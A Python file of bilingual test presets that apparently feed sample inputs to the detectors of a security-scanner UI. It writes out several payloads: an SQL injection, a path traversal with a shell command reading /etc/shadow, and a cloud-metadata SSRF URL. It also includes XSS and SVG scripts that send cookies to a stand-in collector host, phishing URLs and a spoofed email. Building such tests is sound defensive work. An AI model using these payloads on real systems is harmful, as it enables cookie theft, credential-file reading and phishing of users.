"""Safe educational test presets for testing each defensive detector in the UI."""

from __future__ import annotations

import struct
import zlib

SAFE_TEST_PRESETS: dict[str, dict[str, str]] = {
    "safe_url": {
        "label_en": "Safe Official URL",
        "label_ar": "رابط آمن رسمي",
        "mode": "url",
        "value": "https://github.com/advisories",
        "description_en": "Clean official HTTPS URL with zero risk indicators.",
        "description_ar": "مثال لرابط HTTPS رسمي نظيف خالٍ من مؤشرات الخطر.",
    },
    "phishing_lookalike": {
        "label_en": "Phishing + Open Redirect",
        "label_ar": "تصيد وانتحال نطاق + Open Redirect",
        "mode": "url",
        "value": "http://login.paypa1-security-check.example/verify?next=https://redirect-target.example/auth",
        "description_en": "Unencrypted brand-lookalike URL with phishing lures and external redirect.",
        "description_ar": "رابط غير مشفر يقلد علامة تجارية ويستخدم كلمات استدراج ومعامل إعادة توجيه خارجي.",
    },
    "homograph_idn": {
        "label_en": "IDN Homograph Attack",
        "label_ar": "هجوم تشابه الأحرف (Homograph)",
        "mode": "url",
        "value": "https://аpple-support.example/signin",
        "description_en": "Uses a Cyrillic lookalike character ('а') impersonating Latin 'a'.",
        "description_ar": "يحتوي على حرف (а) سيريلي متشابه بصرياً مع الحرف اللاتيني (a) لخداع المستخدم.",
    },
    "sqli_url": {
        "label_en": "SQL Injection in URL",
        "label_ar": "حقن SQL في الرابط (SQL Injection)",
        "mode": "url",
        "value": "https://shop.example/product?id=12' UNION SELECT username,password FROM users--",
        "description_en": "Embedded SQL UNION SELECT query inside a URL parameter.",
        "description_ar": "استعلام SQL مدمج في معامل الرابط لاختبار كشف UNION SELECT.",
    },
    "xss_payload": {
        "label_en": "XSS Event Payload",
        "label_ar": "حقن نصوص برمجية (XSS Payload)",
        "mode": "payload",
        "value": '<img src="x" onerror="fetch(\'https://collector.example/?c=\'+document.cookie)">',
        "description_en": "Educational onerror payload reading document.cookie.",
        "description_ar": "نموذج تعليمي لحدث onerror يقرأ document.cookie لاختبار كاشف XSS.",
    },
    "traversal_cmd": {
        "label_en": "Path Traversal + Cmd Injection",
        "label_ar": "اجتياز المسارات + حقن أوامر",
        "mode": "payload",
        "value": "../../../../etc/passwd; whoami && cat /etc/shadow",
        "description_en": "Combines directory traversal with OS command chaining.",
        "description_ar": "مثال يجمع Path Traversal واستهداف ملفات حساسة مع Command Injection.",
    },
    "ssrf_payload": {
        "label_en": "Cloud Metadata SSRF",
        "label_ar": "مؤشر SSRF لبيانات السحابة",
        "mode": "url",
        "value": "https://app.example/fetch?url=http://169.254.169.254/latest/meta-data/",
        "description_en": "Server-side fetch parameter targeting cloud instance metadata.",
        "description_ar": "محاولة توجيه الطلب الداخلي نحو عنوان Cloud Metadata.",
    },
    "spoofed_email": {
        "label_en": "Spoofed Email + Phishing Link",
        "label_ar": "ترويسة بريد منتحلة + رابط تصيد",
        "mode": "email",
        "value": (
            'From: "PayPal Security" <notice@random-mailer.example>\n'
            "Reply-To: support@collect-replies.example\n"
            "Return-Path: bounce@bulk-sender.example\n"
            "Subject: Urgent Action Required: Verify your account immediately\n"
            "Authentication-Results: mx.example; spf=fail smtp.mailfrom=bulk-sender.example; "
            "dkim=none; dmarc=fail\n\n"
            "Urgent: Your account was temporarily suspended. Verify now:\n"
            "http://verify-paypal-account.example/login"
        ),
        "description_en": "Demonstrates SPF/DKIM/DMARC failures, Reply-To mismatch, and display-name spoofing.",
        "description_ar": "ترويسات بريد توضح فشل SPF/DKIM/DMARC واختلاف Reply-To وانتحال اسم العرض.",
    },
    "safe_png": {
        "label_en": "Clean PNG Image",
        "label_ar": "صورة PNG سليمة",
        "mode": "file",
        "value": "safe-banner.png",
        "description_en": "Valid minimal 1x1 PNG image with matching header and zero embedded payloads.",
        "description_ar": "صورة PNG صالحة بتوقيع سليم بدون أي بيانات مخفية أو أكواد.",
    },
    "xss_svg": {
        "label_en": "Malicious SVG (XSS)",
        "label_ar": "ملف SVG محقون بـ XSS",
        "mode": "file",
        "value": "alert-icon.svg",
        "description_en": "Simulated SVG image containing <script> and onload= event handler.",
        "description_ar": "ملف صورة SVG يحتوي على وسم <script> ومعالج أحداث ضار.",
    },
    "polyglot_jpg": {
        "label_en": "Polyglot JPEG Image",
        "label_ar": "صورة JPEG متعددة الصيغ (Polyglot)",
        "mode": "file",
        "value": "avatar-polyglot.jpg",
        "description_en": "JPEG image with appended PHP/ZIP payload hidden after the FFD9 EOF marker.",
        "description_ar": "صورة JPEG تحتوي على أرشيف وكود مخفي بعد علامة نهاية الصورة.",
    },
    "spoofed_exe": {
        "label_en": "Spoofed Image Executable",
        "label_ar": "ملف تنفيذي منتحل لصورة",
        "mode": "file",
        "value": "invoice_photo.jpg.exe",
        "description_en": "Windows PE header disguised with a double .jpg.exe extension.",
        "description_ar": "ملف تنفيذي يحمل توقيع PE ومموه بامتداد مزدوج.",
    },
}


def _make_minimal_png() -> bytes:
    """Create a valid 1x1 transparent PNG byte stream using stdlib zlib."""
    def chunk(tag: bytes, payload: bytes) -> bytes:
        crc = zlib.crc32(tag + payload) & 0xFFFFFFFF
        return struct.pack(">I", len(payload)) + tag + payload + struct.pack(">I", crc)

    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 6, 0, 0, 0)
    idat = zlib.compress(b"\x00\x00\x00\x00\x00")
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", idat) + chunk(b"IEND", b"")


def build_synthetic_file_preset(preset_key: str) -> tuple[str, bytes] | None:
    """Generate safe synthetic in-memory bytes for file-mode test presets."""
    if preset_key == "safe_png":
        return "safe-banner.png", _make_minimal_png()
    if preset_key == "xss_svg":
        svg = (
            b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)">'
            b"<script>fetch('https://collector.example/?c='+document.cookie)</script>"
            b'<circle cx="24" cy="24" r="20" fill="#38bdf8"/></svg>'
        )
        return "alert-icon.svg", svg
    if preset_key == "polyglot_jpg":
        # Minimal valid JPEG SOI + SOF0 + EOI followed by hidden ZIP + PHP marker
        minimal_jpg = (
            b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
            b"\xff\xc0\x00\x0b\x08\x00\x08\x00\x08\x01\x01\x11\x00"
            b"\xff\xd9"
        )
        trailing = b"PK\x03\x04hidden_payload<?php echo 'simulated_polyglot'; ?>" + b"\x00" * 160
        return "avatar-polyglot.jpg", minimal_jpg + trailing
    if preset_key == "spoofed_exe":
        pe_stub = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00SIMULATED_PE_HEADER" + b"\x00" * 64
        return "invoice_photo.jpg.exe", pe_stub
    return None
